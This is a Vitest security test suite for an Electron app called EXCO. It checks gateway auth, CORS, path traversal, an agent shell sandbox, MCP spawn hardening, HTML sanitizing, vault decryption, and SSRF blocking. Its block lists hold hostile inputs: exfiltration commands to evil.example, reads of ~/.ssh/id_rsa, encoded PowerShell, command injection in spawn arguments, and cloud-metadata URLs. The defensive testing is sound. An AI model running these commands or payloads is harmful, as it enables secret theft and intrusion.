// @vitest-environment node
import { describe, it, expect, beforeAll, afterAll, vi } from 'vitest';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import * as http from 'http';
import Module from 'module';
import { sanitizeHtml } from '../renderer/src/utils/sanitizeHtml';

const rootDir = path.resolve(__dirname, '../..');
const distMainDir = path.join(rootDir, 'dist/main');
const distSharedDir = path.join(rootDir, 'dist/shared');

// eslint-disable-next-line @typescript-eslint/no-var-requires
const moduleAlias = require('module-alias');
moduleAlias.addAliases({
  '@main': distMainDir,
  '@shared': distSharedDir,
});

const originalLoad = (Module as any)._load;
let tempUserDataDir = '';
(Module as any)._load = function (request: string) {
  if (request === 'electron') {
    return {
      app: {
        getPath: () => tempUserDataDir || os.tmpdir(),
        isPackaged: false,
        on: vi.fn(),
      },
      safeStorage: {
        isEncryptionAvailable: () => false,
        encryptString: (s: string) => Buffer.from(s, 'utf8'),
        decryptString: (b: Buffer) => b.toString('utf8'),
      },
      BrowserWindow: class {},
      ipcMain: { handle: vi.fn(), on: vi.fn() },
      shell: { openExternal: vi.fn() },
      clipboard: { writeText: vi.fn() },
      dialog: { showOpenDialog: vi.fn(), showErrorBox: vi.fn() },
    };
  }
  return originalLoad.apply(this, arguments);
};

function httpRequest(
  port: number,
  method: string,
  reqPath: string,
  headers: Record<string, string> = {},
  body?: string
): Promise<{ status: number; headers: http.IncomingHttpHeaders; body: string }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      { hostname: '127.0.0.1', port, method, path: reqPath, headers },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', c => chunks.push(c));
        res.on('end', () => {
          resolve({
            status: res.statusCode || 0,
            headers: res.headers,
            body: Buffer.concat(chunks).toString('utf8'),
          });
        });
      }
    );
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

describe('EXCO Security Hardening Suite (SEC-01..SEC-08)', () => {
  let gatewayMod: any;
  let agentMod: any;
  let mcpMod: any;
  let vaultMod: any;
  let governanceMod: any;
  let dbMod: any;

  beforeAll(async () => {
    tempUserDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'exco-sec-suite-'));
    dbMod = require(path.join(distMainDir, 'database/index.js'));
    await dbMod.initializeDatabase(tempUserDataDir);
    gatewayMod = require(path.join(distMainDir, 'services/exco-gateway.js'));
    agentMod = require(path.join(distMainDir, 'services/workspace-agent.js'));
    mcpMod = require(path.join(distMainDir, 'services/mcp/client.js'));
    vaultMod = require(path.join(distMainDir, 'services/credential-vault.js'));
    governanceMod = require(path.join(distMainDir, 'services/governance/watcher.js'));
  });

  afterAll(() => {
    try { gatewayMod?.stopExcoGateway?.(); } catch {}
    try { dbMod?.closeDatabase?.(); } catch {}
    try { fs.rmSync(tempUserDataDir, { recursive: true, force: true }); } catch {}
  });

  describe('SEC-01: Local Gateway Auth, CORS & DNS Rebinding Protection', () => {
    let gwStatus: any;

    beforeAll(async () => {
      gwStatus = await gatewayMod.startExcoGateway(0);
    });

    it('exposes a non-empty authToken and binds loopback without wildcard CORS', async () => {
      expect(gwStatus.running).toBe(true);
      expect(typeof gwStatus.authToken).toBe('string');
      expect(gwStatus.authToken.length).toBeGreaterThanOrEqual(32);

      const unauthModels = await httpRequest(gwStatus.port, 'GET', '/v1/models');
      expect(unauthModels.status).toBe(401);
      expect(unauthModels.headers['access-control-allow-origin']).not.toBe('*');

      const unauthChat = await httpRequest(
        gwStatus.port,
        'POST',
        '/v1/chat/completions',
        { 'Content-Type': 'application/json' },
        JSON.stringify({ messages: [{ role: 'user', content: 'hi' }] })
      );
      expect(unauthChat.status).toBe(401);

      const foreignOrigin = await httpRequest(gwStatus.port, 'GET', '/v1/models', {
        Authorization: `Bearer ${gwStatus.authToken}`,
        Origin: 'https://evil.example',
      });
      expect(foreignOrigin.status).toBe(403);
      expect(foreignOrigin.headers['access-control-allow-origin']).not.toBe('*');

      const rebindHost = await httpRequest(gwStatus.port, 'GET', '/v1/models', {
        Authorization: `Bearer ${gwStatus.authToken}`,
        Host: 'evil.example:21420',
      });
      expect(rebindHost.status).toBe(403);

      const validReq = await httpRequest(gwStatus.port, 'GET', '/v1/models', {
        Authorization: `Bearer ${gwStatus.authToken}`,
        Host: `127.0.0.1:${gwStatus.port}`,
      });
      expect(validReq.status).toBe(200);
      expect(validReq.headers['x-content-type-options']).toBe('nosniff');
      expect(validReq.headers['x-frame-options']).toBe('DENY');
      expect(validReq.headers['referrer-policy']).toBe('no-referrer');

      expect(typeof gatewayMod.checkGatewayRateLimit).toBe('function');
      const rlKey = `test-rl-${Date.now()}`;
      expect(gatewayMod.checkGatewayRateLimit(rlKey, 2, 60_000).allowed).toBe(true);
      expect(gatewayMod.checkGatewayRateLimit(rlKey, 2, 60_000).allowed).toBe(true);
      const blocked = gatewayMod.checkGatewayRateLimit(rlKey, 2, 60_000);
      expect(blocked.allowed).toBe(false);
      expect(blocked.retryAfterSeconds).toBeGreaterThanOrEqual(1);
    });
  });

  describe('SEC-02: Governance File Path Traversal Prevention', () => {
    it('allows only allowlisted governance filenames inside workspace .exco folder', () => {
      const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'exco-gov-sec-'));
      try {
        expect(typeof governanceMod.resolveSafeGovernancePath).toBe('function');
        const valid = governanceMod.resolveSafeGovernancePath(wsDir, 'rules.md');
        expect(valid).toBe(path.join(fs.realpathSync.native(wsDir), '.exco', 'rules.md'));

        expect(() => governanceMod.resolveSafeGovernancePath(wsDir, '../../outside.md')).toThrow();
        expect(() => governanceMod.resolveSafeGovernancePath(wsDir, '..\\outside.txt')).toThrow();
        expect(() => governanceMod.resolveSafeGovernancePath(wsDir, 'sub/rules.md')).toThrow();
        expect(() => governanceMod.resolveSafeGovernancePath(wsDir, 'arbitrary.md')).toThrow();
      } finally {
        fs.rmSync(wsDir, { recursive: true, force: true });
      }
    });
  });

  describe('SEC-03: Work Agent Shell Sandbox Escape Vectors', () => {
    it('blocks single .. traversal, UNC paths, env var expansion, encoded PS, and network exfil', () => {
      const wsDir = fs.mkdtempSync(path.join(os.tmpdir(), 'exco-cmd-sec-'));
      try {
        expect(typeof agentMod.validateShellCommandWithinWorkspace).toBe('function');

        const blockedCmds = [
          'type ..\\secret.txt',
          'cat ../secret.txt',
          'type \\\\attacker.example\\share\\payload.txt',
          'dir //attacker.example/share',
          'type %APPDATA%\\EXCO\\vault.enc',
          'Get-Content $env:USERPROFILE\\secret.txt',
          'powershell -EncodedCommand ZQBjAGgAbwAgADEA',
          'pwsh -enc ZQBjAGgAbwAgADEA',
          'type C:secret.txt',
          'cat ~/.ssh/id_rsa',
          'curl https://evil.example/exfil?d=1',
          'Invoke-RestMethod https://evil.example',
          'Invoke-WebRequest https://evil.example',
        ];
        for (const cmd of blockedCmds) {
          expect(() => agentMod.validateShellCommandWithinWorkspace(cmd, [wsDir])).toThrow(/blocked/i);
        }

        const safeCmds = ['npm run build', 'npx tsc --noEmit', 'git status -s', 'node dist/app.js'];
        for (const cmd of safeCmds) {
          expect(() => agentMod.validateShellCommandWithinWorkspace(cmd, [wsDir])).not.toThrow();
        }
      } finally {
        fs.rmSync(wsDir, { recursive: true, force: true });
      }
    });
  });

  describe('SEC-05: MCP Client Spawn Hardening', () => {
    it('disables shell execution, rejects shell metacharacters, and filters sensitive env vars', () => {
      expect(typeof mcpMod.buildSafeMcpSpawnSpec).toBe('function');

      expect(() =>
        mcpMod.buildSafeMcpSpawnSpec({
          command: 'npx',
          args: ['-y', 'pkg & calc.exe'],
          env: {},
        })
      ).toThrow();

      expect(() =>
        mcpMod.buildSafeMcpSpawnSpec({
          command: 'npx & calc.exe',
          args: [],
          env: {},
        })
      ).toThrow();

      process.env.EXCO_TEST_SECRET_LEAK = 'should-not-leak';
      try {
        const spec = mcpMod.buildSafeMcpSpawnSpec({
          command: 'node',
          args: ['server.js', '--stdio'],
          env: {
            API_TOKEN: 'ok-tool-token',
            NODE_OPTIONS: '--require=/tmp/evil.js',
            ELECTRON_RUN_AS_NODE: '1',
          },
        });
        expect(spec.shell).toBe(false);
        expect(spec.env.API_TOKEN).toBe('ok-tool-token');
        expect(spec.env.EXCO_TEST_SECRET_LEAK).toBeUndefined();
        expect(spec.env.NODE_OPTIONS).toBeUndefined();
        expect(spec.env.ELECTRON_RUN_AS_NODE).toBeUndefined();
      } finally {
        delete process.env.EXCO_TEST_SECRET_LEAK;
      }
    });
  });

  describe('SEC-06: HTML Sanitizer Allowlist & Beacon Prevention', () => {
    it('strips style, class, srcset, ping, media elements, and remote image beacons', () => {
      const overlay = sanitizeHtml('<div style="position:fixed;inset:0" class="fixed inset-0 z-50">Spoof</div>');
      expect(overlay).not.toContain('style=');
      expect(overlay).not.toContain('class=');

      const beacon = sanitizeHtml('<img src="https://evil.example/log?secret=123" srcset="https://evil.example/2" alt="x">');
      expect(beacon).not.toContain('evil.example');

      const media = sanitizeHtml('<video><source src="https://evil.example/a.mp4"></video>');
      expect(media).not.toContain('<video');
      expect(media).not.toContain('<source');

      const safeLink = sanitizeHtml('<a href="https://github.com/Bishnucd/EXCO" ping="https://evil.example">Link</a>');
      expect(safeLink).toContain('href="https://github.com/Bishnucd/EXCO"');
      expect(safeLink).toContain('rel="noopener noreferrer"');
      expect(safeLink).not.toContain('ping=');
    });
  });

  describe('SEC-08: Credential Vault Fail-Closed Decryption & GCM Tag Length', () => {
    it('rejects malformed non-JSON ciphertext in decrypt() instead of returning raw string', async () => {
      await expect(vaultMod.decrypt('not-encrypted-plaintext')).rejects.toThrow();
    });

    it('rejects AES-256-GCM payloads with truncated auth tags or invalid IV length', async () => {
      const encrypted = await vaultMod.encrypt('super-secret-value');
      const parsed = JSON.parse(encrypted);
      const shortTag = Buffer.from(parsed.tag, 'base64').subarray(0, 4).toString('base64');
      await expect(
        vaultMod.decrypt(JSON.stringify({ ...parsed, tag: shortTag }))
      ).rejects.toThrow(/Invalid encrypted payload parameters/i);

      const shortIv = Buffer.from(parsed.iv, 'base64').subarray(0, 4).toString('base64');
      await expect(
        vaultMod.decrypt(JSON.stringify({ ...parsed, iv: shortIv }))
      ).rejects.toThrow(/Invalid encrypted payload parameters/i);
    });
  });

  describe('SEC-09: Studio URL SSRF & Credential-in-URL Blocking', () => {
    it('blocks cloud metadata IPs and embedded credentials in ComfyUI and VoiceStudio URLs', () => {
      // eslint-disable-next-line @typescript-eslint/no-var-requires
      const videoMod = require('@main/services/video-studio');
      // eslint-disable-next-line @typescript-eslint/no-var-requires
      const voiceMod = require('@main/services/voice-studio');

      for (const badUrl of [
        'http://169.254.169.254/latest/meta-data/',
        'http://metadata.google.internal',
        'http://100.100.100.200',
        'http://0.0.0.0:8188',
        'http://user:pass@127.0.0.1:8188',
        'file:///etc/passwd',
      ]) {
        expect(() => videoMod.validateComfyBaseUrl(badUrl)).toThrow();
        expect(() => voiceMod.validateVoiceStudioUrl(badUrl)).toThrow();
      }

      expect(videoMod.validateComfyBaseUrl('http://127.0.0.1:8188/')).toBe('http://127.0.0.1:8188');
      expect(voiceMod.validateVoiceStudioUrl('http://localhost:7860/')).toBe('http://localhost:7860');
    });
  });
});
